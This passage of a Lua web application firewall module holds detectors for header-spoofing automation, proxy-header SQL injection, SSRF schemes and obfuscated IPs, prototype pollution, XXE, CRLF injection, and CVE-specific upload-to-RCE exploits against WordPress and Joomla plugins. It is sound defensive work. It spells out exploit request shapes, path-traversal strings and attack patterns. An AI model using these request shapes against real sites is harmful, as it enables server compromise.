-- headers and never trips the tell.
--
-- Unlike the crawler list this is NOT a suppress: an in-app hit is still
-- recorded, under its own tag (NO_FETCH_META_IN_APP), so the pool stays
-- measurable and separable in waf_activity, and the future challenge-score
-- weight for it is decided on data. A token here is a more attractive spoof
-- than a crawler name (a stack appending "musical_ly" would pass as a person
-- everywhere else, not as a bot), which is exactly why it must not buy a
-- silent skip of the shadow. The edge log formats carry no X-Requested-With,
-- so an app-package header gate could not be verified from captures; add one
-- only from a capture that shows the header on these navigations, not from
-- memory of what Android WebViews "usually" send.
--
-- 2026-10-06 (7-day read on seven nodes): afma-sdk, Google Mobile Ads' WebView —
-- a person tapping a paid ad inside an app (`; wv)`, referer
-- googleads.g.doubleclick.net, gclid in the URL). Challenging it would cost the
-- customer the click.
local IN_APP_UA_TOKENS = {
  "musical_ly", "afma-sdk",
}
-- ua_has_token: plain-substring scan of a lowercased UA against one of the
-- named-token lists above (shared by the crawler and in-app checks so the two
-- can never drift).
local function ua_has_token(ua, list)
  for i = 1, #list do
    if has(ua, list[i]) then return true end
  end
  return false
end
local function ua_is_in_app_browser(ua)
  -- ua is already lowercased by the caller.
  return ua_has_token(ua, IN_APP_UA_TOKENS)
end
-- ua_is_declared_crawler: true when the UA self-identifies as a known crawler /
-- link-preview / AI bot. These legitimately ship sparse headers (no Sec-Fetch,
-- often no Accept-Language) yet also carry a `Chrome/` token for render-compat,
-- so they would trip the fetch-metadata tell below. They are a SEPARATE, known
-- category — kept out of that shadow measurement so it reflects browser-CLAIMING
-- automation, not honest bots. This is logonly hygiene, NOT a security boundary:
-- verified-bot exemption for any future ENFORCEMENT is the challenge/PTR layer's
-- job (a UA token is spoofable, so it must never gate an adverse action). The skip
-- only ever SUPPRESSES a fire — it can never cause one — so a loose match here is
-- safe (it just exempts, never accuses).
local function ua_is_declared_crawler(ua)
  -- ua is already lowercased by the caller.
  return ua_has_token(ua, CRAWLER_UA_TOKENS)
end

-- detect_fetch_metadata_missing: the edge-only "Sec-Fetch tell" (Track-2 Stage 1b,
-- docs/challenge.md §11). A request that CLAIMS a modern Sec-Fetch-capable
-- browser but ships none of the headers such a browser always sends on a page
-- navigation is an automation stack that only spoofed its User-Agent.
--
-- Stacked, deliberately conservative (logonly SHADOW — measure the FP rate via
-- waf_fp_hunt before this weight ever feeds a score). ALL of:
--   1. method GET|HEAD and Accept contains text/html  → a top-level page
--      navigation (assets/XHR carry their own Sec-Fetch-Dest, out of scope).
--   1a. NOT an infrastructure path (`/robots.txt`, `/.well-known/*`) — those are
--      fetched header-poor by crawlers and ACME/DCV/security validators.
--   2. NO Sec-Fetch-* header at all.
--   3. NO Accept-Language.
--   4. UA claims Chrome >= 76 or Firefox >= 90         → a browser that WOULD
--      send Sec-Fetch (Chrome 76+/FF 90+). Safari is intentionally excluded:
--      Sec-Fetch is only Safari 16.4+ (Mar 2023) and old iOS is a live FP
--      population — and headless stacks overwhelmingly spoof Chrome anyway.
--   5. NOT a self-declared crawler (ua_is_declared_crawler).
--   6. A named in-app browser (ua_is_in_app_browser) that satisfies 1-5 gets
--      NO_FETCH_META_IN_APP instead of the tell proper — checked LAST, so a UA
--      that is also a declared crawler, or a fetch of an infra path, never
--      reaches it.
-- A real browser NORMALLY satisfies 1+4 but never 2+3 together; an honest
-- curl/wget/python client fails 4 (it doesn't claim a browser). The known
-- exceptions — a real Chromium WebView inside a social app ships neither header
-- on a navigation (clause 6), and crawlers/validators fetch infra paths
-- header-poor (clause 1a) — are handled explicitly, which is why this rule can
-- never be promoted past logonly on the "no real browser trips it" argument
-- alone. Returns one of three tags, or nil:
--   NO_FETCH_META_NO_ACCEPT_LANG — the tell proper (browser-claiming automation);
--   NO_FETCH_META_IN_APP         — clause 6: a named in-app browser
--                                  (IN_APP_UA_TOKENS) that satisfies 1-5; still
--                                  recorded, separable, weighted on its own, and
--                                  clamped to logonly by the caller (cfm_waf.lua)
--                                  whatever the rule's mode — measurement only.
--   NO_FETCH_META_GFE            — clause 7: a ",gzip(gfe)" (Google-front-end
--                                  relayed) UA that satisfies 1-6; measured
--                                  apart, follows the rule's mode (not clamped).
--
-- Two suppress-only carve-outs return nil instead of measuring (they can only
-- stand the rule down, never accuse): infrastructure paths (`/robots.txt`,
-- `/.well-known/*` — hit by crawlers + ACME/DCV/security validators that claim
-- `text/html` yet ship no other browser headers) and self-declared bots (clause
-- 5's named tokens). A flagged client's real page fetches still trip it.
--
-- ⚠️ LOAD-BEARING INVARIANT — the "no Accept-Language" clause (3) is NOT optional.
-- Sec-Fetch is HTTPS-only (fetch-metadata spec), and this WAF also runs on the
-- plain-HTTP :80 vhost, where a REAL browser sends NO Sec-Fetch either — so on
-- HTTP clause (2) is satisfied by every real browser and Accept-Language is the
-- ONLY thing separating them from automation. Dropping clause (3) to "strengthen"
-- the rule would mass-false-positive on real HTTP browser traffic. Keep both.
--
-- Cheap-first ordering: the Sec-Fetch/Accept-Language checks stand down the common
-- case (a real browser, which sends both) before the ~50-token crawler scan, so
-- that loop only runs for the tiny set that already looks header-poor.
function _M.detect_fetch_metadata_missing(headers, method, path)
  headers = headers or {}
  method = lower(method or "get")
  if method ~= "get" and method ~= "head" then return nil end

  -- (1) HTML navigation only.
  local accept = lower(headers["accept"] or headers["Accept"] or "")
  if not has(accept, "text/html") then return nil end

  -- (1a) Infrastructure paths that legitimate crawlers and ACME/DCV/security
  -- validators fetch (they claim text/html but ship no other browser headers)
  -- are a separate category: measuring the tell there is noise, not signal — the
  -- same client's real page fetches still trip it. Suppress-only (path is
  -- spoofable, but this can only stand the rule DOWN). Placed AFTER the text/html
  -- gate so lower(path) runs only for the nav set, not every asset/XHR GET (the
  -- cheap-first ordering this detector documents). `path` is the request path
  -- only (no query); nil is treated as "".
  local p = lower(path or "")
  -- robots.txt / .well-known (ACME/DCV/security validators), the IAB ad-verification
  -- files (ads.txt/app-ads.txt crawlers: RhythmOne, code200 — 612 hygiene 2026-09-23),
  -- and feed endpoints (RSS pollers claim text/html but ship no browser headers).
  -- Suppress-only (path is spoofable, but this can only stand the rule DOWN).
  if p == "/robots.txt" or p == "/ads.txt" or p == "/app-ads.txt"
     or begins(p, "/.well-known/") or p:match("/feed/?$") then return nil end

  -- (2) Any Sec-Fetch-* present → a real browser (or a stack that bothers to send
  -- them); stand down. Presence, not value — a present-but-empty header still
  -- counts as "sent". This eliminates the common case (real HTTPS browsers) first.
  if headers["sec-fetch-site"] or headers["Sec-Fetch-Site"]
     or headers["sec-fetch-mode"] or headers["Sec-Fetch-Mode"]
     or headers["sec-fetch-dest"] or headers["Sec-Fetch-Dest"]
     or headers["sec-fetch-user"] or headers["Sec-Fetch-User"] then
    return nil
  end

  -- (3) A real browser always sends its language preferences. Presence, not value
  -- (matches the Sec-Fetch treatment above): a present-but-empty Accept-Language
  -- still counts as "sent". This is the load-bearing HTTP clause (see header note).
  if headers["accept-language"] ~= nil or headers["Accept-Language"] ~= nil then
    return nil
  end

  local ua = lower(headers["user-agent"] or headers["User-Agent"] or "")
  if ua == "" then return nil end -- empty UA is rule_bad_ua's job, not this tell

  -- (4) UA must claim a Sec-Fetch-capable browser, else it isn't "lying".
  local claims = false
  local cver = ua:match("chrome/(%d+)")
  if cver and tonumber(cver) >= 76 then
    claims = true
  else
    local fver = ua:match("firefox/(%d+)")
    if fver and tonumber(fver) >= 90 then claims = true end
  end
  if not claims then return nil end

  -- (5) Known crawlers are a separate category — never part of this measurement.
  -- After every cheap gate, so this ~50-token scan (and clause 6's) runs only
  -- for the already-header-poor tiny set.
  if ua_is_declared_crawler(ua) then return nil end

  -- (5b) Viber's link-preview fetcher (612 hygiene 2026-09-23): a header-poor
  -- navigation with a FIXED stale build UA and no self-identifying token,
  -- landing on shared product/article URLs — the largest benign pool in the
  -- tell (~1.2k hits/7d from ~1k GR residential IPs). The preview hop gives no
  -- other signal (the separate og:image fetch does carry a "Viber/" token), so
  -- key on the build string (plain substring — a longer UA still matches).
  -- Suppress-only, and sound ONLY because this rule is
  -- logonly MEASUREMENT: a spoofed build buys no bypass (the tell enforces
  -- nothing), and when Viber bumps the build this simply stops matching and the
  -- hit falls back to the generic tag. Revisit if 612 is ever promoted.
  if has(ua, "chrome/108.0.5359.98") then return nil end

  -- (6) In-app browsers (a person inside TikTok & co.) are real navigations that
  -- happen to ship header-poor: the tell's known false-positive pool, not
  -- automation. Recorded under their own tag, never silently dropped (see
  -- IN_APP_UA_TOKENS for why a suppress would be the wrong shape here).
  if ua_is_in_app_browser(ua) then return "NO_FETCH_META_IN_APP" end

  -- (7) ",gzip(gfe)" — Google's front end appends it to a request it relays
  -- (2026-10-06: ~90 hits/7d, Google LLC plus some mobile-carrier egress,
  -- ordinary article URLs). Could be a person behind a Google proxy or a bot on
  -- Google infrastructure, and the string is trivially spoofable, so it is
  -- neither suppressed nor clamped: its own tag, measured apart, following the
  -- rule's mode. Whether it deserves an exemption is decided on its own counts
  -- before any promotion (keyed on Google's ranges, not on the string).
  if has(ua, "gzip(gfe)") then return "NO_FETCH_META_GFE" end

  return "NO_FETCH_META_NO_ACCEPT_LANG"
end

-- [top-8] Single-quote SQLi in proxy IP headers.
-- Source: uusec proxy-header-sql-injection.lua.
-- Why: some apps log or query-build using XFF/X-Real-IP without sanitization.
--
-- Note: the original detector also flagged "non-string (table) value" as
-- PROXY_HDR_INJECT — i.e. the same header sent more than once. A 2026-05
-- log review found that branch was an FP factory: carrier-grade NAT (Vodafone
-- TR) and chained edge proxies legitimately produce multiple XFF headers,
-- and real users browsing normal pages were getting challenged. The
-- duplicate-header signal is too weak to act on by itself, so we drop it
-- and keep only the single-quote SQLi check (which is unambiguous).
-- header_string() collapses any table value to the first non-empty string
-- so the quote scan still works on duplicated XFFs.
function _M.detect_proxy_header_sqli(headers)
  headers = headers or {}
  local suspects = {
    ["x-forwarded-for"] = headers["x-forwarded-for"] or headers["X-Forwarded-For"],
    ["x-real-ip"]       = headers["x-real-ip"]       or headers["X-Real-IP"],
    ["client-ip"]       = headers["client-ip"]        or headers["Client-IP"],
    ["x-client-ip"]     = headers["x-client-ip"]      or headers["X-Client-IP"],
  }
  for hname, hval in pairs(suspects) do
    if hval ~= nil then
      local s = header_string(hval)
      if has(s, "'") then
        return "PROXY_HDR_SQLI:" .. hname
      end
    end
  end
  return nil
end


-- ─────────────────────────────────────────────────────────────────────────────
-- RESEARCH ADDITIONS – ARGS / BODY INJECTION CHECKS
-- ─────────────────────────────────────────────────────────────────────────────

-- [top-9a] SSRF via dangerous protocol schemes and IP obfuscation.
-- Source: uusec universal-attack.lua (protocol list + IP obfuscation patterns).
-- Notes:
--   * Only flag schemes that are never legitimate in form parameter values.
--     http:// and https:// are intentionally excluded (redirect/callback params).
--   * IP obfuscation checks are narrow to avoid FP: octal, hex, and decimal
--     longform IPs inside :// scheme context only.
function _M.detect_ssrf_proto(args, body, _ns)
  local s = _ns or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if s == "" then return nil end

  if has(s, "file://")        then return "SSRF_FILE" end
  if has(s, "gopher://")      then return "SSRF_GOPHER" end
  if has(s, "dict://")        then return "SSRF_DICT" end
  if has(s, "ldap://")        then return "SSRF_LDAP" end
  if has(s, "ldaps://")       then return "SSRF_LDAPS" end
  if has(s, "tftp://")        then return "SSRF_TFTP" end
  -- Coinminer pool URL scheme. Folded into rule 701 (rather than added as
  -- part of a future X2 detector) per the X2/rule-701 design call recorded
  -- in docs/waf.md row 16. X2 will then cover only the tool/pool fingerprints.
  if has(s, "stratum+tcp://") then return "SSRF_STRATUM" end
  if has(s, "stratum+ssl://") then return "SSRF_STRATUM" end
  -- sftp:// and ftp:// in param values are suspicious but occur in some
  -- legitimate file-picker integrations; tag them differently for easier triage
  if has(s, "sftp://")   then return "SSRF_SFTP" end
  if has(s, "ftp://")    then return "SSRF_FTP" end

  -- Octal IPv4 notation: 0177.0.0.1 = 127.0.0.1
  -- Restrict to URL-host context (://) to avoid ad/tracking token false positives.
  if s:match("://0[0-7]+%.0[0-7]+%.0[0-7]+%.0[0-7]+") then
    return "SSRF_OCTAL_IP"
  end
  -- Hex IPv4: 0x7f000001
  if s:match("://0x[0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]%f[^0-9a-f]") then
    return "SSRF_HEX_IP"
  end
  -- Decimal longform IP inside a URL: ://2130706433 (= 127.0.0.1). Only a
  -- value an IPv4 address can be (<= 4294967295): a 10-digit number above it
  -- is no address, and a shop admin searching `https://4932498770` (a phone
  -- number pasted into the link box) was challenged for it (2026-11-16).
  for d in s:gmatch("://([0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9])%f[^0-9]") do
    if tonumber(d) <= 4294967295 then return "SSRF_DWORD_IP" end
  end

  return nil
end

-- Whether a post's link to `file:///C:/Users/` may be let go (ssrf_proto_tag): PHP reads
-- `file:///C:/Users/../../etc/passwd` on Linux, so not where anything in the text is a way
-- up, a base for a path elsewhere, or becomes one in an app that works on it once more
-- (decodes entities, strips slashes, tags or odd bytes). The whole text is looked at: a
-- quote in it may be part of the path to the app. A list of the known ways, not a proof.
function _M.file_link_plain(s)
  -- a browser drops a tab or a line end inside an address
  if s:find("[%c\\]") then s = s:gsub("%c+", ""):gsub("\\[tnrf]", "") end
  s = s:gsub("amp;", "") -- `&amp;#46;` is `&#46;` once decoded
  if s:find("%%%x%x") or s:find("\\%w") or s:find("&#", 1, true) or s:find("&num", 1, true) or s:find("&percnt", 1, true) or s:find("&period", 1, true)
    or s:find("&sol", 1, true) or s:find("&bsol", 1, true) or s:find("&tab", 1, true) or s:find("&newline", 1, true)
    or s:find("<base", 1, true) or s:find("&lt;base", 1, true) or s:find(":base", 1, true) then return false end
  -- two dots and a slash with nothing but signs, spaces, entities or bytes past ASCII
  -- between them; then the same without the tags (`.<b>./`). A `<` ends the first, or the
  -- end of a sentence would be one (`...</p>`).
  s = s:gsub("&lt;", "<"):gsub("&gt;", ">"):gsub("&%w*;", "")
  if s:find("%.[^%w./<]*%.[^%w./<]*[/\\]") then return false end
  s = s:gsub("<[^<>]*>", "")
  return not s:find("%.[^%w./]*%.[^%w./]*[/\\]")
end

-- What rule 701 makes of a hit of detect_ssrf_proto: its tag, or nil when all it stands
-- on is one of three things ordinary content carries (docs/waf.md FP case 15):
--   * a JavaScript stack frame, `(file:///srv/app/x.js:10:5)`: a page scanner posts them
--     in its report. Only a path of letters, digits and `_./-` that ends in a script's
--     name, line and column: it names no file to read;
--   * a post's link to a file on its author's own PC (`<a href="file:///C:/Users/..."`),
--     where file_link_plain;
--   * a phone number, `tel://2102345678`. Only behind `tel`, and only in decimal: a server
--     speaks too many other schemes to name those that are harmless.
-- Neither `file://` is let go where `../` or `..\` stands anywhere in the text.
-- Only what makes each one match is taken out, never what stands around it, and the rest is
-- read again as before: the next `file://`, then every other scheme, then the numbers.
-- ftp_ok: an ftp:// here is a plugin's own setting, and hides no number behind a `file://`.
function _M.ssrf_proto_tag(tag, s, ftp_ok)
  if tag == "SSRF_FILE" then
    if s:find("../", 1, true) or s:find("..\\", 1, true) then return tag end
    s = s:gsub("%(file://(/[a-z0-9_./%-]*%.js:%d+:%d+%))", "( %1")
    if s:find("file:///%a:/users/") and _M.file_link_plain(s) then
      s = s:gsub("(<a[%s+][^<>]-href=\\?[\"'])file://(/%a:/users/)", "%1 %2")
    end
    if ftp_ok then s = s:gsub("%f[%a]ftp://", " ") end
    tag = _M.detect_ssrf_proto(nil, nil, s)
  end
  if tag ~= "SSRF_DWORD_IP" then return tag end
  s = s:gsub("%f[%w]tel://(%d)", "tel %1")
  return _M.detect_ssrf_proto(nil, nil, s)
end

-- [top-9b] JavaScript prototype pollution.
-- Source: uusec universal-attack.lua.
-- __proto__ and constructor.prototype in JSON bodies or args are the two
-- canonical pollution vectors in Node.js/JS backend frameworks.
function _M.detect_js_proto(args, body, _ns)
  local s = _ns or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if s == "" then return nil end

  if has(s, "__proto__") then return "JS_PROTO_PROTO" end
  if has(s, "constructor") and (has(s, ".prototype") or has(s, "[prototype")) then
    return "JS_PROTO_CONSTRUCTOR"
  end

  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- RESEARCH ADDITIONS – BODY CHECKS
-- ─────────────────────────────────────────────────────────────────────────────

-- [top-10a] XXE – XML External Entity injection.
-- Source: uusec xxe-attack.lua.
-- Only scans XML / form-encoded / text bodies.  Checks for SYSTEM or PUBLIC
-- entity declarations which are the canonical XXE primitives.
function _M.detect_xxe(body, headers)
  if not body or body == "" then return nil end

  headers = headers or {}
  local ct = lower(headers["content-type"] or headers["Content-Type"] or "")

  -- Skip clearly non-XML binary / JSON bodies to limit false positives
  if ct ~= ""
     and not has(ct, "xml")
     and not has(ct, "text/")
     and not has(ct, "application/x-www-form-urlencoded") then
    return nil
  end

  local bl = lower(cap(body, CFG.max_scan_len))

  if (has(bl, "<!doctype") or has(bl, "<!entity")) and has(bl, "system") then
    return "XXE_SYSTEM"
  end
  if has(bl, "<!entity") and has(bl, "public") then
    return "XXE_PUBLIC"
  end

  return nil
end

-- An external entity or external DTD in the body (lowercased, capped): the
-- `<!ENTITY name SYSTEM "…">` / `<!ENTITY name PUBLIC "…" "…">` (a parameter
-- entity `<!ENTITY % name SYSTEM …>` too) an XXE needs, or a DOCTYPE naming
-- an external DTD by SYSTEM (`<!DOCTYPE r SYSTEM "http://…/x.dtd">`, the
-- out-of-band XXE / SSRF probe with no ENTITY in the body). A DOCTYPE PUBLIC
-- (SVG / XHTML's w3.org DTD) is not counted. Rule 307 blocks only on this;
-- its looser matches stay at challenge_v2.
function _M.xxe_external_entity(body)
  if not body or body == "" then return false end
  local bl = lower(cap(body, CFG.max_scan_len))
  local init = 1
  while true do
    local s, e = bl:find("<!doctype", init, true)
    if not s then break end
    local decl = bl:sub(e + 1, e + 400):match("^[^>%[]*")
    -- (HTML5's legacy doctype, `<!DOCTYPE html SYSTEM "about:legacy-compat">`,
    -- names no DTD.)
    if decl:find("%s+system%s*[\"']") and not decl:find("about:legacy-compat", 1, true) then return true end
    init = e + 1
  end
  init = 1
  while true do
    local s, e = bl:find("<!entity", init, true)
    if not s then return false end
    local decl = bl:sub(e + 1, e + 400):match("^[^>]*")
    if decl:find("%s+system%s*[\"']") or decl:find("%s+public%s*[\"']") then return true end
    init = e + 1
  end
end

-- s holds a CR or LF, then only non-word bytes, then `kw` (a pattern):
-- the linear form of s:find("[\r\n]%W*" .. kw). That pattern restarted from
-- every CR/LF and ran its `%W*` over the whole non-word run after it, so a
-- body of newlines was quadratic. A CR/LF and the keyword are joined by
-- non-word bytes only when the CR/LF lies in the non-word run that ends
-- right before the keyword, so walk back from each keyword over that run.
local function crlf_then(s, kw)
  local init = 1
  while true do
    local ks = s:find(kw, init)
    if not ks then return false end
    local j = ks - 1
    while j >= 1 do
      local c = s:byte(j)
      if c == 13 or c == 10 then return true end
      if (c >= 48 and c <= 57) or (c >= 65 and c <= 90) or (c >= 97 and c <= 122) then break end
      j = j - 1
    end
    init = ks + 1
  end
end
_M.crlf_then = crlf_then

-- [top-10b] CRLF / HTTP response-splitting injection.
-- Source: uusec http-response-splitting.lua.
-- Checks for CR or LF followed by a header name in args and body.
-- Also checks for URL-encoded %0d%0a sequences.
function _M.detect_crlf_injection(args, body)
  -- Cap args and body independently so a padded query string can't evict the
  -- body from CRLF-injection detection (audit F09; this detector builds its
  -- own scan surface rather than taking the shared get_norm_ab string).
  local a = cap(args or "", CFG.max_scan_len)
  local b = cap(body or "", CFG.max_scan_len)
  local s = a .. "&" .. b
  if s == "" then return nil end

  -- Lowercase once and match the header names against the lowercased copy.
  -- Response headers are conventionally capitalized (Set-Cookie:, Location:),
  -- so a raw newline + capitalized header name must still trip the raw branch
  -- (audit F34; the raw branch used to match the lowercase literals against the
  -- unlowered `s` and missed canonical casing). lower() leaves CR/LF bytes
  -- untouched, so the [\r\n] anchor is unaffected. `sl` is the full surface
  -- (args+body); `al` is the args-only surface used for the FP-prone headers.
  local sl = lower(s)
  local al = lower(a)

  -- Content-Type / Content-Length are LOW-IMPACT response-splitting targets and
  -- the dominant FP source: they appear legitimately in request BODIES all the
  -- time — every multipart/form-data part header, and page-builder / API / oEmbed
  -- save payloads that embed HTTP header text (a wp-admin/admin-ajax page-builder
  -- POST carrying `\r\nContent-Type:` in its data tripped CRLF_CONTENT_TYPE — a
  -- confirmed FP against a logged-in admin, 2026-07). A request-BODY param is
  -- essentially never reflected into a *response* Content-Type/Length header, so
  -- scope these two to the ARGS surface only (query-string reflection is the real
  -- vector). Set-Cookie / Location are HIGH-impact (session fixation / open
  -- redirect) and CAN be reflected from a body, so they stay full-surface
  -- (args+body). This GENERALISES — and subsumes — the earlier multipart-only
  -- carve-out (#1109): a body Content-Type is now tolerated whether or not the
  -- request is multipart, so no request Content-Type header inspection is needed.

  -- Raw CR/LF followed by a header keyword
  if crlf_then(al, "content%-type%s*:")   then return "CRLF_CONTENT_TYPE" end
  if crlf_then(al, "content%-length%s*:") then return "CRLF_CONTENT_LENGTH" end
  if crlf_then(sl, "set%-cookie%s*:")     then return "CRLF_SET_COOKIE" end
  if crlf_then(sl, "location%s*:")        then return "CRLF_LOCATION" end

  -- URL-encoded CRLF sequences. Content-Type stays args-scoped here too (else a
  -- body carrying a literal `%0a` before `Content-Type:` re-trips the same FP as
  -- CRLF_URL_ENCODED); Set-Cookie / Location decode the full surface.
  if has(sl, "%0d%0a") or has(sl, "%0a") then
    local function decode(x)
      return (x:gsub("%%0d%%0a", "\r\n"):gsub("%%0d", "\r"):gsub("%%0a", "\n"))
    end
    local decoded = decode(sl)
    if crlf_then(decode(al), "content%-type%s*:") or
       crlf_then(decoded, "set%-cookie%s*:")      or
       crlf_then(decoded, "location%s*:")         then
      return "CRLF_URL_ENCODED"
    end
  end

  return nil
end

-- [CVE] Simple File List (WordPress) unauthenticated upload -> rename RCE.
-- Covers CVE-2025-34085 and CVE-2020-36847 (same plugin, same endpoints, same
-- png->php exploit; the ACSC July-2026 CMS campaign probes this).
--
-- Two vulnerable endpoints under /wp-content/plugins/simple-file-list/:
--   ee-upload-engine.php — unauth multipart upload; the exploit uploads PHP code
--                          disguised as an image (filename .png, image/png).
--   ee-file-engine.php    — unauth rename; the exploit renames the uploaded file
--                          to .php/.phtml/.php3/.php5 = code execution.
--
-- Fingerprint is keyed on ENDPOINT + exploit marker, NOT on parameter names:
-- public PoCs use different field names for the rename (oldFile/newFile vs
-- eeFileOld/eeFileAction/eeListFolder), so param-name matching would be fragile.
-- Near-zero FP: no legitimate flow renames TO a php-executable extension through
-- ee-file-engine.php, and no legitimate image upload carries a `<?php` open tag.
-- `method` is expected already lowercased (m_lower from the caller).
-- php-executable extension at a value boundary. Kept in step with bad_fname()
-- in detect_upload_filename (rule 401): .php[%d]* / .phtm[l] / .pht / .phar. If
-- that set grows, grow this too (they intentionally match the same engine-mapped
-- extensions; bad_fname is a nested local, so this is a parallel matcher).
-- Rule 331 (SHW.is_exec) reuses it for a shell command's output name.
local function _cve_sfl_has_exec_ext(s)
  if s:find("%.pht%f[%W]")       then return true end  -- .pht
  if s:find("%.phtml?%f[%W]")    then return true end  -- .phtm / .phtml
  if s:find("%.phar%f[%W]")      then return true end  -- .phar
  if s:find("%.php[0-9]*%f[%W]") then return true end  -- .php / .php3 / .php5 / .php7 / .php56 / .php74 (MultiPHP handlers)
  return false
end

function _M.detect_cve_simple_file_list_upload(uri, method, args, body, headers)
  if method ~= "post" then return nil end
  local u = lower(uri or "")

  -- Rename leg (the RCE trigger): POST to ee-file-engine.php whose args/body
  -- carries a php-executable rename target. Zero legitimate use.
  if has(u, "/simple-file-list/ee-file-engine.php") then
    local s = lower(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
    if _cve_sfl_has_exec_ext(s) then
      return "RENAME_TO_PHP"
    end
  end

  -- Upload leg: POST to ee-upload-engine.php carrying PHP content. REUSE the
  -- hardened rule-402 scanner (detect_upload_content) instead of a naive
  -- `<?php` substring — 402 already mitigates the binary-image false positive
  -- (a `<?php` byte run appearing by chance in a large uploaded image; see the
  -- note above detect_upload_content). We only add CVE attribution when 402's
  -- content check fires on THIS endpoint.
  if has(u, "/simple-file-list/ee-upload-engine.php") then
    if _M.detect_upload_content(body, headers) then
      return "UPLOAD_PHP"
    end
  end

  return nil
end

-- [CVE] Joomla JCE (< 2.9.99.5) unauthenticated arbitrary PHP file upload -> RCE.
-- CVE-2026-48907 (ACSC July-2026 CMS campaign; CISA KEV). JCE's "profile
-- import" admin action is reachable unauthenticated and accepts a multipart
-- upload that is written under /tmp and served as PHP.
--
-- Exploit request (public PoC 0xgh057r3c0n/CVE-2026-48907):
--   POST /index.php?option=com_jce   (multipart/form-data)
--     task = profiles.import
--     profile_file = <file>  filename "cve-....xml.php" (double-ext -> .php),
--                            Content-Type application/xml, PHP payload inside.
--
-- Fingerprint keyed on the exact component (option=com_jce) + action
-- (task=profiles.import) + a php-executable UPLOAD FILENAME — NOT on the
-- volatile random filename or the CSRF field. Near-zero FP: a legitimate JCE
-- profile import ships an .xml/.zip profile, never a php-executable file. Reuse
-- the hardened rule-401 matcher (detect_upload_filename) so the
-- double-extension / alt-handler coverage AND the multipart/form-data
-- content-type gate come for free. `method` is m_lower from the caller.
--
-- Note: the generic rule 401 (WAF_UPLOAD_FNAME) would also catch this php
-- upload; the check() call site runs this BEFORE 401 so the CVE reason wins
-- attribution for the same request.
function _M.detect_cve_joomla_jce_profile_import(uri, method, args, body, headers)
  if method ~= "post" then return nil end
  -- Cheap gate FIRST: option=com_jce lives in the query string (uri/args), both
  -- small — check it before touching the (capped) body, so the ~99.9% of POSTs
  -- that aren't JCE traffic skip the body copy (mirrors the SFL detector, which
  -- gates on its endpoint path first).
  local qs = lower((uri or "") .. "&" .. (args or ""))
  if not has(qs, "com_jce") then return nil end
  -- Match the distinctive VALUE substring, not `key=value` — the PoC sends both
  -- `files=` and `data=`, so requests encodes EVERYTHING as multipart and `task`
  -- becomes a field part (`name="task"\r\n\r\nprofiles.import`), never a literal
  -- `task=profiles.import` pair. `profiles.import` is the JCE action value; it
  -- rides in the body (accept it from the query surface too).
  if not (has(qs, "profiles.import")
          or has(lower(cap(body or "", CFG.max_scan_len)), "profiles.import")) then
    return nil
  end
  -- Exploit marker: a php-executable file in the multipart upload (also gates
  -- on multipart/form-data internally). The com_jce + profiles.import + php-exec
  -- upload triple is what makes this near-zero FP — a legitimate JCE profile
  -- import ships an .xml/.zip profile, never a php file.
  if _M.detect_upload_filename(body, headers) then
    return "PROFILE_IMPORT"
  end
  return nil
end

-- [CVE] Ninja Forms "File Uploads" add-on unauthenticated arbitrary file upload
-- + path traversal -> RCE. CVE-2026-0740 (ACSC July-2026 CMS campaign).
--
-- Exploit request (public PoC 0xgh057r3c0n/CVE-2026-0740):
--   POST /wp-admin/admin-ajax.php   (multipart/form-data)
--     action  = nf_fu_upload                      (the vulnerable add-on action)
--     nonce, form_id, field_id
--     image_jpg = ../../../                        (path-traversal dest path)
--     files-<field_id> = <file>                    (arbitrary upload; RCE if .php)
--   (preceded by action=nf_fu_get_new_nonce to mint the nonce.)
--
-- Keyed on the SPECIFIC action `nf_fu_upload` — a bare admin-ajax.php match is
-- deliberately NOT enough (WAF_CVE.md §6: form submissions are common). The
-- action alone is a legitimate upload handler, so we additionally require an
-- exploit marker: (A) a php-executable upload filename (a contact form never
-- accepts a .php), or (B) path traversal in the `image_jpg` dest-path param
-- (../ is never a legitimate upload destination). `method` is m_lower.
function _M.detect_cve_ninja_forms_fu_upload(uri, method, args, body, headers)
  if method ~= "post" then return nil end
  -- Cheap gate FIRST: the endpoint is admin-ajax.php (tiny), check it before
  -- touching the (capped) body.
  if not has(lower(uri or ""), "admin-ajax.php") then return nil end
  -- The vulnerable action value. In the PoC it rides as a multipart field
  -- (`name="action"\r\n\r\nnf_fu_upload`), so match the distinctive value
  -- substring, not a `key=value` pair. `nf_fu_` is the add-on's action prefix.
  local scope = lower(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if not has(scope, "nf_fu_upload") then return nil end
  -- Marker A: php-executable file in the multipart upload (RCE payload). Also
  -- gates on multipart/form-data internally.
  if _M.detect_upload_filename(body, headers) then
    return "UPLOAD_PHP"
  end
  -- Marker B: path traversal in the image_jpg dest-path VALUE specifically —
  -- NOT anywhere in the buffer. A whole-buffer `../` scan false-positives on a
  -- legitimate upload of a code/config file whose CONTENT contains `../` (e.g.
  -- `require('../../lib')`), which lands in the capped body after the fields.
  -- Extract the value from both urlencoded (image_jpg=<v>) and multipart
  -- (name="image_jpg"\r\n\r\n<v>) encodings and test only that. `image_jpg=../`
  -- is never a legitimate upload destination.
  local function _trav(v)
    if not v or v == "" then return false end
    return has(v, "../") or has(v, "..\\") or has(v, "..%2f")
        or has(v, "..%5c") or has(v, "%2e%2e")
  end
  if _trav(scope:match("image_jpg=([^&\r\n]*)"))
     or _trav(scope:match('name="image_jpg".-\r?\n\r?\n([^\r\n]*)'))
     or _trav(scope:match("name='image_jpg'.-\r?\n\r?\n([^\r\n]*)")) then
    return "TRAVERSAL"
  end
  return nil
end

-- [CVE] Elementor Pro Forms unauthenticated arbitrary file upload -> RCE.
-- CVE-2026-32475 (Elementor Pro < 4.2.2; File Upload form field). The plugin
-- validates and moves an upload in two separate loops that disagree about an
-- empty file entry: validation() `return`s on the first UPLOAD_ERR_NO_FILE
-- (blank-filename) part — abandoning the extension blocklist for every LATER
-- part — while process_field() only `continue`s past it and still moves the
